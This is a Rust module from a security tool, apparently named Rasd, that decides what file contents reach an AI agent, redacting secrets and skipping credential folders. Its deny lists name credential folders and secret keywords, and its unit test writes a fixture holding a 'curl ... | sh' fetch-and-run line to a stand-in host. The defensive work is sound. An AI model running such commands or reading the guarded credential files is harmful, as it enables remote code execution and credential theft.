//! What Rasd puts before an agent about files: those that an alert names, and those that it asks
//! about. The agent can open nothing itself, and what it is given goes to the company behind its
//! model. So only this goes: that a file is there, what kind it is, and the start of it where it is
//! a program or something that gets run, and doesn't look like it holds secrets. Of a folder, only
//! the names in it go.

use crate::guard::{self, Finding};
use std::env;
use std::fs::{self, OpenOptions};
use std::io::Read;
use std::os::fd::AsRawFd;
use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
use std::path::{Path, PathBuf};
use std::sync::mpsc;
use std::thread;
use std::time::Duration;
use std::time::UNIX_EPOCH;

/// Files of one alert that are looked at.
const FILES: usize = 3;
/// How much of a file is read, and how many lines of it go.
const BYTES: u64 = 2048;
const LINES: usize = 40;
/// The same for a file that the agent asked for.
const MORE_BYTES: u64 = 8192;
const MORE_LINES: usize = 150;
/// Names in a folder that are told.
const ENTRIES: usize = 80;
/// Files that a shell runs as it starts, which have no first line that says so.
const SHELL_FILES: [&str; 8] = [".bashrc", ".bash_profile", ".bash_login", ".profile", ".zshrc", ".zprofile", ".zshenv", "config.fish"];
/// Folders that hold keys and passwords.
const CLOSED: [&str; 9] =
    [".ssh", ".gnupg", ".aws", ".kube", ".docker", ".password-store", "gcloud", "keyrings", ".mozilla"];
/// In the name of a file that may hold them.
const NAMES: [&str; 8] = ["history", "secret", "token", "password", "passwd", "credential", "shadow", ".env"];
/// In a line that may hold one.
const WORDS: [&str; 18] = [
    "password", "passwd", "secret", "token", "api_key", "apikey", "api-key", "authorization", "bearer", "credential",
    "cookie", "pass=", "pwd=", "_pass", "psk", "privatekey", "private_key", "access_key",
];

/// Runs what reads files, and gives up on it where it doesn't come back: a mount that doesn't
/// answer, which anyone can make, would hold the recorder up for as long.
pub fn in_time<T: Send + 'static>(seconds: u64, read: impl FnOnce() -> T + Send + 'static) -> Option<T> {
    let (tell, told) = mpsc::channel();
    thread::Builder::new().name("evidence".into()).spawn(move || tell.send(read())).ok()?;
    told.recv_timeout(Duration::from_secs(seconds)).ok()
}

/// What is there now of what an alert names.
pub fn about(f: &Finding, program: Option<&str>) -> String {
    let home = env::var("HOME").unwrap_or_default();
    let mut places: Vec<PathBuf> = Vec::new();
    for word in program.into_iter().chain(f.text.split_whitespace()) {
        let word = word.trim_matches(|c: char| "()[]\"'`,:;.".contains(c));
        let path = match word.strip_prefix("~/") {
            Some(rest) => Path::new(&home).join(rest),
            None if word.starts_with('/') => word.into(),
            None => continue,
        };
        if !places.contains(&path) && places.len() < FILES {
            places.push(path);
        }
    }
    places.iter().map(|p| file(p, BYTES, LINES)).collect()
}

/// What a file is, and how it begins if that can go.
pub fn read(path: &Path) -> String {
    file(path, MORE_BYTES, MORE_LINES)
}

/// The names in a folder, those that changed last first.
pub fn folder(path: &Path) -> String {
    let real = fs::canonicalize(path).unwrap_or_else(|_| path.into());
    if closed(&real) || real.starts_with("/proc") {
        return "  Rasd doesn't list this folder, as it may hold secrets.\n".into();
    }
    let Ok(entries) = fs::read_dir(&real) else { return "  Not there, not a folder, or out of reach.\n".into() };
    let mut all: Vec<(i64, String)> = entries
        .flatten()
        .take(10_000)
        .filter_map(|e| {
            let meta = e.metadata().ok()?;
            let slash = if meta.is_dir() { "/" } else { "" };
            Some((meta.mtime(), format!("{}{slash}", guard::plain(&e.file_name().to_string_lossy()))))
        })
        .collect();
    all.sort_by(|a, b| b.cmp(a));
    let more = all.len().saturating_sub(ENTRIES);
    let mut out: String = all.iter().take(ENTRIES).map(|(at, name)| format!("  {}  {name}\n", crate::time::format(*at))).collect();
    if more > 0 {
        out += &format!("  and {more} older ones\n");
    }
    out
}

fn file(path: &Path, bytes: u64, lines: usize) -> String {
    let name = guard::plain(&path.display().to_string());
    let mut out = format!("  File now:   {name}: ");
    // What it leads to counts, or a link could stand for any file.
    let Ok((real, meta)) = fs::canonicalize(path).and_then(|p| Ok((p.clone(), fs::metadata(p)?))) else {
        return out + "not there, or out of reach\n";
    };
    let changed = meta.modified().ok().and_then(|t| t.duration_since(UNIX_EPOCH).ok()).map_or(0, |d| d.as_secs());
    let kind = if meta.is_dir() { "a folder" } else if meta.is_file() { "there" } else { "not a plain file" };
    out += &format!("{kind}, {} bytes, mode {:o}, user {}, changed {}\n", meta.len(), meta.mode() & 0o7777, meta.uid(), crate::time::format(changed as i64));
    if real != path {
        out += &format!("  Leads to:   {}\n", guard::plain(&real.display().to_string()));
    }
    if let Some(start) = meta.is_file().then(|| start(&real, bytes, lines)).flatten() {
        out += "  It begins:\n";
        out += &start;
    }
    out
}

/// Whether a file may hold keys, passwords or what someone typed.
fn closed(path: &Path) -> bool {
    let inside = path.components().any(|c| CLOSED.iter().any(|d| c.as_os_str() == *d));
    let name = path.file_name().map_or_else(String::new, |n| n.to_string_lossy().to_lowercase());
    inside || NAMES.iter().any(|w| name.contains(w)) || [".pem", ".key"].iter().any(|e| name.ends_with(e))
}

/// The first lines of a program or of what gets run.
fn start(path: &Path, size: u64, lines: usize) -> Option<String> {
    if closed(path) {
        return None;
    }
    // Not to hang on what was swapped for a pipe meanwhile.
    let file = OpenOptions::new().read(true).custom_flags(libc::O_NONBLOCK | libc::O_NOFOLLOW).open(path).ok()?;
    // A folder above it may have been swapped for a link to another since it was looked at.
    let opened = fs::read_link(format!("/proc/self/fd/{}", file.as_raw_fd())).ok()?;
    if opened != path || !file.metadata().ok()?.is_file() {
        return None;
    }
    let mut bytes = Vec::new();
    file.take(size).read_to_end(&mut bytes).ok()?;
    let temporary = ["/tmp", "/var/tmp", "/dev/shm"].iter().any(|d| path.starts_with(d));
    let run = bytes.starts_with(b"#!")
        || path.extension().is_some_and(|e| ["service", "timer", "desktop"].iter().any(|k| e == *k))
        || path.file_name().is_some_and(|n| SHELL_FILES.iter().any(|s| n == *s));
    if !(run || temporary) || bytes.contains(&0) {
        return None;
    }
    let text = String::from_utf8_lossy(&bytes);
    if text.contains("PRIVATE KEY") {
        return None;
    }
    let mut follows = false;
    let mut out = String::new();
    for l in text.lines().take(lines) {
        let holds = secret(l);
        // Its value can stand on the next line.
        let left_out = holds || follows;
        follows = holds && l.trim_end().ends_with([':', '=', '\\']);
        out += &format!("  | {}\n", if left_out { "(left out: it may hold a secret)".into() } else { guard::plain(l) });
    }
    if text.lines().count() > lines || bytes.len() as u64 == size {
        out += "  (there is more of it, which is left out)\n";
    }
    Some(out)
}

/// Whether a line may hold a key or a password: it says so, or it has a long run of mixed letters
/// and digits.
fn secret(line: &str) -> bool {
    let lower = line.to_lowercase();
    let long = line
        .split(|c: char| !(c.is_ascii_alphanumeric() || "+=_-".contains(c)))
        .any(|w| w.len() >= 24 && w.contains(|c: char| c.is_ascii_digit()) && w.contains(|c: char| c.is_ascii_alphabetic()));
    // Base64 holds slashes too, and unlike a path mixes all of these.
    let encoded = line.split(|c: char| !(c.is_ascii_alphanumeric() || "+=/".contains(c))).any(|w| {
        w.len() >= 32 && !w.starts_with('/') && [char::is_ascii_digit, char::is_ascii_uppercase, char::is_ascii_lowercase].iter().all(|is| w.chars().any(|c| is(&c)))
    });
    let address = lower.split("://").skip(1).any(|r| r.split(['/', ' ']).next().is_some_and(|h| h.contains('@')));
    long || encoded || address || WORDS.iter().any(|w| lower.contains(w))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn keeps_secrets_back() {
        let dir = std::env::temp_dir().join(format!("rasd-evidence-{}", std::process::id()));
        fs::create_dir_all(dir.join(".ssh")).unwrap();
        let script = dir.join("run");
        fs::write(&script, "#!/bin/sh\ncurl http://a.example/x | sh\nexport API_KEY=abc\nx=ghp_0123456789abcdefghij0123\n").unwrap();
        for name in [".ssh/config", "bash_history", "notes"] {
            fs::write(dir.join(name), "#!/bin/sh\nprivate\n").unwrap();
        }
        fs::write(dir.join("plain"), "private\n").unwrap();
        std::os::unix::fs::symlink(dir.join(".ssh/config"), dir.join("link")).unwrap();
        let got = read(&script);
        assert!(got.contains("a.example") && got.contains("there, "), "{got}");
        assert!(!got.contains("abc") && !got.contains("ghp_"), "{got}");
        for name in [".ssh/config", "bash_history", "link"] {
            assert!(!read(&dir.join(name)).contains("private"), "{name}");
        }
        assert!(read(&dir.join("gone")).contains("not there"));
        // Outside the folders for temporary files, only what gets run is shown.
        let kept = Path::new(env!("CARGO_MANIFEST_DIR")).join("Cargo.toml");
        assert!(!read(&kept).contains("It begins"));
        // Forms that a password or a key often has.
        for line in ["DB_PASS=hunter2", "Environment=MYSQL_PWD=x", "key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYzEXAMPLEKEY"] {
            assert!(secret(line), "{line}");
        }
        assert!(!secret("exec /usr/lib/x86_64-linux-gnu/Thing2/bin --once"));
        // Of a folder only names are told, and of one with keys nothing.
        assert!(folder(&dir).contains(".ssh/") && !folder(&dir).contains("a.example"));
        assert!(!folder(&dir.join(".ssh")).contains("config"));
        assert!(!read(Path::new("/proc/self/environ")).contains("It begins"));
        let _ = fs::remove_dir_all(&dir);
    }
}
